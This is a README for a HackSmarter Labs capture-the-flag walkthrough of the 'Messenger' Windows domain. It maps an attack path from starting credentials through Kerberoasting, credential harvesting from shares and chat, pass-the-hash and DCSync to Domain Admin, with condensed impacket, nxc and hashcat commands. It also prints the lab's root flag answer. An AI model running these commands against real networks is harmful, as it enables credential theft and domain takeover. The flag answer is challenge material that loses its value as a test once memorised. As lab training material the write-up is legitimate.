<div align="center">

<img src="assets/messenger-hero.gif" alt="Messenger exploitation demo: starting creds to Domain Admin to root" width="920"/>

# Messenger — HackSmarter Labs Walkthrough

**Windows Server 2022 Domain Assessment** · **Medium** · **SMB · Kerberoast · PTH · DCSync**

[![Platform](https://img.shields.io/badge/PLATFORM-HackSmarter%20Labs-7c3aed?style=for-the-badge)](https://www.hacksmarter.org/)
[![Difficulty](https://img.shields.io/badge/DIFFICULTY-Medium-f59e0b?style=for-the-badge)](#)
[![Category](https://img.shields.io/badge/CATEGORY-Active%20Directory%20%C2%B7%20SMB%20%C2%B7%20Kerberoast-0ea5e9?style=for-the-badge)](#)
[![Status](https://img.shields.io/badge/STATUS-ROOTED-22c55e?style=for-the-badge)](#)
[![Author](https://img.shields.io/badge/AUTHOR-Sharat%20S%20Unnithan-111827?style=for-the-badge&logo=github)](https://github.com/SHARAT-S-UNNITHAN)

**Target:** DC01 (10.1.166.161), FILESRV01 (10.1.31.172), MSGSRV01 (10.1.6.3) · **Domain:** sern.local  
**Date:** 2026-12-19 UTC  
**Author:** [Sharat S Unnithan](https://github.com/SHARAT-S-UNNITHAN)

[📖 Full Walkthrough](Guide.md) · [🧭 Step-by-Step Guide](Guide.md) · [✅ Answers](answers.txt) · [🗂 Evidence](evidence/)

</div>

---

## 🏆 Answers at a Glance

| Question | Answer | Where it came from |
| :--- | :--- | :--- |
| **What is the root flag?** | `cc49b632f5deb30dca58eac332f73dc2` | `C:\Users\Administrator\Desktop\root.txt` on DC01, read via Pass-the-Hash NTLM hash of Administrator against DC01 WinRM (Pwn3d!). |
| **What is the user flag?** | (none — root-only challenge) | — |

---

## 🗺️ Attack Path

```mermaid
flowchart LR
    A(["Starting creds<br/>kyoma:FutureGadget17"]) --> B(["nxc smb on all 3 hosts"])
    B --> C(["BloodHound: svc_backup, nae, moeka, braun"])
    C --> D(["Kerberoast svc_backup<br/>→ ibm.2000"])
    D --> E(["svc_backup → FILE MANAGEMENT group (LDAP)"])
    E --> F(["DEV share → ChipmunKid314 → nae valid SMB/WINRM"])
    F --> G(["Moeka PTH → WinRM/SMB on MSGSRV01<br/>Pwn3d"])
    G --> H(["Moeka Desktop → reminders.xls → SoTextMeMaybe2026!"])
    H --> I(["Helpdesk Chat (Output Messenger UI, moeka creds) → Braun: ILov3CRTBr4unTube!"])
    I --> J(["braun:ILov3CRTBr4unTube! → SMB/LDAP valid DC01/FILESRV01/MSGSRV01"])
    J --> K(["DCSync via impacket-dacledit → all domain NTLM hashes"])
    K --> L(["PTH Administrator → WinRM on DC01<br/>Pwn3d"])
    L --> M(["DC01 Desktop → root.txt → cc49b632f5deb30dca58eac332f73dc2"])
```

```text
No initial creds beyond kyoma:FutureGadget17
  ──▶ nxc smb kyoma valid on DC01/FILESRV01/MSGSRV01
  ──▶ BloodHound: 9 users, 53 groups, svc_backup SPN LegacyBackup/sern.local
  ──▶ Kerberoast svc_backup → password ibm.2000 (hashcat + rockyou)
  ──▶ svc_backup:ibm.2000 → LDAP add to FILE MANAGEMENT group → DEV/HR shares READ/WRITE
  ──▶ DEV share → ipython_notebook_config.py → ChipmunKid314 → nae valid SMB/WINRM on FILESRV01
  ──▶ nae WinRM "Pwn3d!" → explore MSGSRV01 as ae user
  ──▶ Moeka local SAM dump → NT hash → PTH WinRM/SMB on MSGSRV01 "Pwn3d!"
  ──▶ Moeka Desktop → reminders.xls → SoTextMeMaybe2026! (computer and chat credentials)
  ──▶ Output Messenger web UI Helpdesk chat (moeka creds) → Braun: ILov3CRTBr4unTube!
  ──▶ braun:ILov3CRTBr4unTube! → SMB/LDAP valid on all 3 hosts, BloodHound WriteDacl ACE
  ──▶ DCSync via impacket-dacledit (braun WriteDacl ACE on domain) → all domain NTLM hashes
  ──▶ PTH Administrator NTLM hash → WinRM on DC01 "Pwn3d!"
  ──▶ DC01 Desktop → root.txt → cc49b632f5deb30dca58eac332f73dc2
```

---

## 📸 Screenshot Walkthrough

> All screenshots are authentic lab captures. Captures from the reference walkthrough lab show that instance's `192.168.186.x` lab IPs; the target table above records this engagement's `10.1.x` addresses. Hashes are redacted and unrelated spreadsheet rows are omitted.

<table>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/01-recon.png" alt="nxc SMB spray with kyoma:FutureGadget17 valid on DC01, FILESRV01 and MSGSRV01"/>
      <br/><sub><b>01 · Recon</b> — nxc SMB spray confirms kyoma:FutureGadget17 on DC01, FILESRV01 and MSGSRV01.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/02-kerberoast.png" alt="hashcat mode 13100 reports Cracked for the svc_backup TGS hash from rockyou.txt, recovering ibm.2000 (hash redacted)"/>
      <br/><sub><b>02 · Kerberoast</b> — hashcat -m 13100 cracks the svc_backup TGS hash from rockyou.txt → ibm.2000 (hash redacted).</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/03-ldap-mod.png" alt="bloodyAD adds svc_backup to the FILE MANAGEMENT group over LDAP"/>
      <br/><sub><b>03 · LDAP group add</b> — bloodyAD adds svc_backup to FILE MANAGEMENT → DEV/HR shares become READ,WRITE.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/04-reminders.png" alt="LibreOffice Calc view of reminders.xls showing moeka / SoTextMeMaybe2026! / computer and chat"/>
      <br/><sub><b>04 · reminders.xls</b> — Excel sheet on Moeka's desktop: moeka / SoTextMeMaybe2026! / computer and chat.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/05-helpdesk.png" alt="Output Messenger Helpdesk chat logged in as moeka reveals Braun's password ILov3CRTBr4unTube!"/>
      <br/><sub><b>05 · Helpdesk chat</b> — Output Messenger web UI opened with moeka creds reveals Braun: ILov3CRTBr4unTube!.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/06-dcsync.png" alt="impacket-dacledit writes a DCSync ACE for braun on DC=SERN,DC=LOCAL and reports DACL modified successfully"/>
      <br/><sub><b>06 · DCSync ACE</b> — impacket-dacledit writes a DCSync ACE for braun on DC=SERN,DC=LOCAL (DACL backed up, modified successfully); secretsdump then dumps the hashes.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/07-root-flag.png" alt="evil-winrm pass-the-hash login as Administrator on DC01 with hash redacted; whoami returns sern&#92;administrator"/>
      <br/><sub><b>07 · Domain Admin</b> — WinRM pass-the-hash as Administrator on DC01 returns sern\administrator (NTLM hash redacted); root.txt was read from Administrator's desktop → cc49b632f5deb30dca58eac332f73dc2.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/08-kerberoastable.png" alt="BloodHound All Kerberoastable Users query returns SVC_BACKUP@SERN.LOCAL"/>
      <br/><sub><b>08 · Kerberoastable target</b> — BloodHound query identifies SVC_BACKUP@SERN.LOCAL as Kerberoastable.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/09-shares-rw.png" alt="nxc smb --shares as svc_backup on FILESRV01 shows DEV and HR shares with READ,WRITE permissions"/>
      <br/><sub><b>09 · Share access</b> — After the group add, svc_backup sees DEV and HR as READ,WRITE on FILESRV01.</sub>
    </td>
  </tr>
  <tr>
    <td width="33%" valign="top">
      <img src="assets/screenshots/10-nae-winrm.png" alt="nxc winrm with nae:ChipmunKid314 reports Pwn3d! on FILESRV01"/>
      <br/><sub><b>10 · Foothold as nae</b> — nxc WinRM with nae:ChipmunKid314 reports Pwn3d! on FILESRV01.</sub>
    </td>
    <td width="33%" valign="top">
      <img src="assets/screenshots/11-writedacl.png" alt="BloodHound graph shows BRAUN@SERN.LOCAL has WriteDacl over SERN.LOCAL"/>
      <br/><sub><b>11 · WriteDacl path</b> — BloodHound shows BRAUN@SERN.LOCAL holds WriteDacl on the domain object SERN.LOCAL.</sub>
    </td>
  </tr>
</table>

---

## 🧩 Key Vulnerabilities

| # | Finding | Impact |
| :---: | :--- | :--- |
| 1 | Starting credentials kyoma:FutureGadget17 valid on all 3 hosts | Initial foothold into SMB on DC01/FILESRV01/MSGSRV01 |
| 2 | svc_backup Kerberoastable SPN LegacyBackup/sern.local | Password ibm.2000 recovered via hashcat/rockyou |
| 3 | LDAP group modification: svc_backup added to FILE MANAGEMENT | DEV/HR shares on FILESRV01 become READ/WRITE |
| 4 | DEV share → ipython_notebook_config.py → ChipmunKid314 → nae valid SMB/WINRM | Pivot from svc_backup to nae user |
| 5 | nae WinRM "Pwn3d!" on FILESRV01 | Access to MSGSRV01 exploration as ae user |
| 6 | Moeka local SAM dump → NT hash → PTH WinRM/SMB "Pwn3d!" on MSGSRV01 | Lateral move to MSGSRV01 as moeka |
| 7 | Moeka Desktop → reminders.xls → SoTextMeMaybe2026! | Credentials for Output Messenger web UI |
| 8 | Output Messenger Helpdesk chat (moeka creds) → Braun: ILov3CRTBr4unTube! | Credential discovery via chat |
| 9 | braun has WriteDacl ACE on domain → DCSync path | All domain NTLM hashes dumped via impacket-dacledit + secretsdump |
| 10 | PTH Administrator NTLM hash → WinRM on DC01 "Pwn3d!" | Full domain compromise → root.txt |

---

## ⚡ Hero Commands (condensed)

```bash
# 0. VPN & recon
ip -brief addr                           # tun0 10.200.146.165/16
nmap -Pn -p- -T4 --open 10.1.166.161   # 3 hosts, SMB/WinRM/RDP

# 1. Starting creds verification
nxc smb 10.1.166.161 10.1.31.172 10.1.6.3 -u kyoma -p 'FutureGadget17' -d sern.local

# 2. BloodHound
bloodhound-python -u kyoma -p 'FutureGadget17' -d sern.local -ns 10.1.166.161 -c All --zip

# 3. Kerberoast svc_backup
impacket-GetUserSPNs sern.local/kyoma:'FutureGadget17' -dc-ip 10.1.166.161 -target-domain sern.local -request -outputfile evidence/kerberoast_svc_backup.hash
hashcat -m 13100 -a 0 evidence/kerberoast_svc_backup.hash /usr/share/wordlists/rockyou.txt -O -o evidence/kerberoast_cracked.txt

# 4. LDAP group add (svc_backup → FILE MANAGEMENT)
# Python ldap3 script (see Guide.md Step 6)

# 5. DEV share → ChipmunKid314 → nae SMB/WINRM
smbclient //FILESRV01/DEV -U 'sern.local\svc_backup%ibm.2000' -m SMB3 -c 'get ipython_notebook_config.py'

# 6. Moeka PTH WinRM
H=$(grep '^moeka:1000:' /home/shrdx/Documents/Messenger-private/sam_secretsdump_raw.txt | cut -d: -f4)
nxc winrm 10.1.6.3 -u moeka -H "$H" -d sern.local

# 7. Reminders.xls extract
python3 - <<'EOF'
import xlrd; wb=xlrd.open_workbook('evidence/reminders.xls')
for sh in wb.sheets(): 
    for r in range(sh.nrows): 
        vals=[sh.cell_value(r,c) for c in range(sh.ncols)]
        if any(str(v).strip() for v in vals): print(r, vals)
EOF

# 8. Output Messenger web UI (chisel tunnel + browser, moeka:SoTextMeMaybe2026!)

# 9. DCSync via dacledit
impacket-dacledit 'sern.local/braun:ILov3CRTBr4unTube!' -dc-ip 10.1.166.161 -target-dn 'DC=SERN,DC=LOCAL' -action write -rights DCSync -principal braun
impacket-secretsdump 'sern.local/braun:ILov3CRTBr4unTube!@10.1.166.161' -just-dc-ntlm > evidence/dcsync_raw.txt

# 10. PTH Administrator on DC01
AH=$(grep '^Administrator:500:' /home/shrdx/Documents/Messenger-private/dcsync_raw.txt | cut -d: -f4)
nxc winrm 10.1.166.161 -u Administrator -H "$AH" -d sern.local

# 11. Root flag
nxc winrm 10.1.166.161 -u Administrator -H "$AH" -d sern.local -X 'Get-Content -Raw C:\Users\Administrator\Desktop\root.txt'
# → cc49b632f5deb30dca58eac332f73dc2
```

---

## 📂 Repository Structure

```text
Messenger-HackSmarter-Labs-Walkthrough/
├── README.md                  ← animated overview + screenshots + answers summary
├── Guide.md                   ← detailed step-by-step teaching guide
├── Messenger_Walkthrough.txt  ← plain-text engagement notes + evidence index
├── answers.txt                ← clean question → answer mapping
├── assets/
│   ├── messenger-hero.gif      ← animated hero GIF
│   └── screenshots/           ← 11 authentic lab captures (PNG; hashes redacted)
│       01-recon.png
│       02-kerberoast.png
│       03-ldap-mod.png
│       04-reminders.png
│       05-helpdesk.png
│       06-dcsync.png
│       07-root-flag.png
│       08-kerberoastable.png
│       09-shares-rw.png
│       10-nae-winrm.png
│       11-writedacl.png
├── evidence/
│   └── (redacted public evidence copies — raw in Messenger-private/)
│       reminders_xls_extracted.txt
│       output_messenger_helpdesk_chat.txt
│       output_messenger_helpdesk_chat.png
│       nxc_winrm_moeka_pth_domain.txt
│       nxc_winrm_moeka_pth_local.txt
│       kerberoast_svc_backup_redacted.txt
│       kerberoast_cracked_redacted.txt
│       dcsync_redacted.txt
│       sam_secretsdump_redacted.txt
│       bloodhound/20261219210538_bloodhound.zip (extracted JSON only)
│       dacledit_before_write.txt through dacledit_final_verify.txt
│       group_membership_final_verify.txt
│       root_flag_proof.txt
│       admin_dc_enum.txt
│       moeka_enum.txt, moeka_enum2.txt
│       evilwinrm_download_reminders2.txt, evilwinrm_download_reminders.txt
│       evilwinrm_upload_chisel.txt
│       cleanup_msgsrv01_chisel.txt through remove_from_file_management.txt
│       reg_save_hives.txt, reg_save_sam_attempt.txt
├── .gitignore                 ← excludes Messenger-private/, raw hashes, SAM/SYSTEM saves, private keys, cookies.txt
```

| File | Description |
| :--- | :--- |
| [`Guide.md`](Guide.md) | Step-by-step teaching guide for every phase |
| [`Messenger_Walkthrough.txt`](Messenger_Walkthrough.txt) | Full engagement notes: commands, outputs, dead ends and cleanup |
| [`answers.txt`](answers.txt) | Question → answer mapping with exact sources |
| [`assets/messenger-hero.gif`](assets/messenger-hero.gif) | Animated overview of the exploit chain |
| [`assets/screenshots/`](assets/screenshots/) | Authentic lab capture screenshots for each stage |
| [`evidence/`](evidence/) | Redacted public evidence copies |

---

## ⚡️ Cleanup

All target modifications reverted before packaging:

- Removed svc_backup from FILE MANAGEMENT group (LDAP delete)
- Deleted C:\Users\svc_backup\SAM.save and SYSTEM.save from FILESRV01 C$ share
- Verified FILE MANAGEMENT group now empty
- Restored DC01 DACL via dacledit restore (original braun ACE removed)
- Killed all chisel/nxc/http processes
- No private material in public repo; raw hashes/dumps in Messenger-private/

---

## ⚠️ Disclaimer

This walkthrough documents an **authorized CTF lab environment**. Do not test
these techniques against systems without explicit written permission. All private
material (raw hashes, SAM/SYSTEM saves, private SSH keys, raw credential dumps)
stays in `Messenger-private/` and is excluded from the public repository.

---

## ✅ Answers at a Glance

| Question | Answer | Source |
| :--- | :--- | :--- |
| **What is the root flag?** | `cc49b632f5deb30dca58eac332f73dc2` | `C:\Users\Administrator\Desktop\root.txt` on DC01 via PTH Administrator NTLM hash → WinRM |
| **What is the user flag?** | (none — root-only challenge) | — |
